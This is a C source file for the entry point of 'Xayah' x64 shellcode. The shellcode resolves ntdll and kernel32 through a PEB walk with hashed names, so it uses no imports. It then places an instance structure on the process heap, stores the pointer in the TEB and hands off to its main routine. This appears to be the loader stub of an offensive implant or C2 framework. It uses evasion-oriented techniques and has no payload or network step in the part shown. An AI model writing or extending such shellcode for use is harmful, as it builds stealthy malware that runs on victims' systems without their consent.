/*
 * Main.c: Xayah x64 shellcode entry point
 *
 * Called from Start() (asm .text$A).
 *
 * 1. Locate Ntdll and Kernel32 from the PEB (no library calls)
 * 2. Allocate INSTANCE on the current process heap
 * 3. Store the pointer in TEB.ArbitraryUserPointer (offset 0x28, x64)
 *    → always writable, no VirtualProtect needed
 * 4. Call XayahMain()
 */
#include <Xayah.h>
#include <Win32.h>
#include <Memory.h>
#include <Debug.h>

/* ------------------------------------------------------------------ */
/* Main entry point (called from Start in asm)                         */
/* ------------------------------------------------------------------ */

XAYAH VOID Main( VOID )
{
    INSTANCE XayahInst = { 0 };

    XDBG( "Main: entry" );

    /* Core modules from PEB (PEB walk, no imports) */
    XayahInst.Modules.Ntdll    = LdrModulePeb( HASH_NTDLL );
    XayahInst.Modules.Kernel32 = LdrModulePeb( HASH_KERNEL32 );

    XDBG( "Main: PEB walk done" );

    if ( !XayahInst.Modules.Ntdll ) {
        XDBG( "Main: NTDLL NULL -> abort" );
        return;
    }

    /* Minimal resolution to allocate the heap */
    XayahInst.Win32.RtlAllocateHeap =
        (FN_RtlAllocateHeap)LdrFunction( XayahInst.Modules.Ntdll, HASH_RTLALLOCATEHEAP );

    if ( !XayahInst.Win32.RtlAllocateHeap ) {
        XDBG( "Main: RtlAllocateHeap NULL -> abort" );
        return;
    }

    /* TEB -> ProcessHeap
     * MinGW hides ProcessHeap inside _PEB -> raw offset 0x30 (x64) */
    XayahInst.Teb         = NtCurrentTeb();
    XayahInst.ProcessHeap = *(PVOID*)( (ULONG_PTR)XayahInst.Teb->ProcessEnvironmentBlock + 0x30 );

    if ( !XayahInst.ProcessHeap ) {
        XDBG( "Main: ProcessHeap NULL -> abort" );
        return;
    }

    XDBG( "Main: heap found, alloc INSTANCE" );

    /* Allocate INSTANCE on the heap (managed memory, not the stack) */
    PINSTANCE pInst = (PINSTANCE)XayahInst.Win32.RtlAllocateHeap(
        XayahInst.ProcessHeap,
        HEAP_ZERO_MEMORY,
        sizeof(INSTANCE)
    );
    if ( !pInst ) {
        XDBG( "Main: RtlAllocateHeap INSTANCE failed -> abort" );
        return;
    }

    MemCopy( pInst, &XayahInst, sizeof(INSTANCE) );
    RtlSecureZeroMemory( &XayahInst, sizeof(INSTANCE) );

    /*
     * Store the pointer in TEB.ArbitraryUserPointer (offset 0x28, x64)
     * -> always writable, no VirtualProtect required
     */
    InstancePointer = pInst;

    XDBG( "Main: instance stored in TEB -> XayahMain" );

    XayahMain();
}
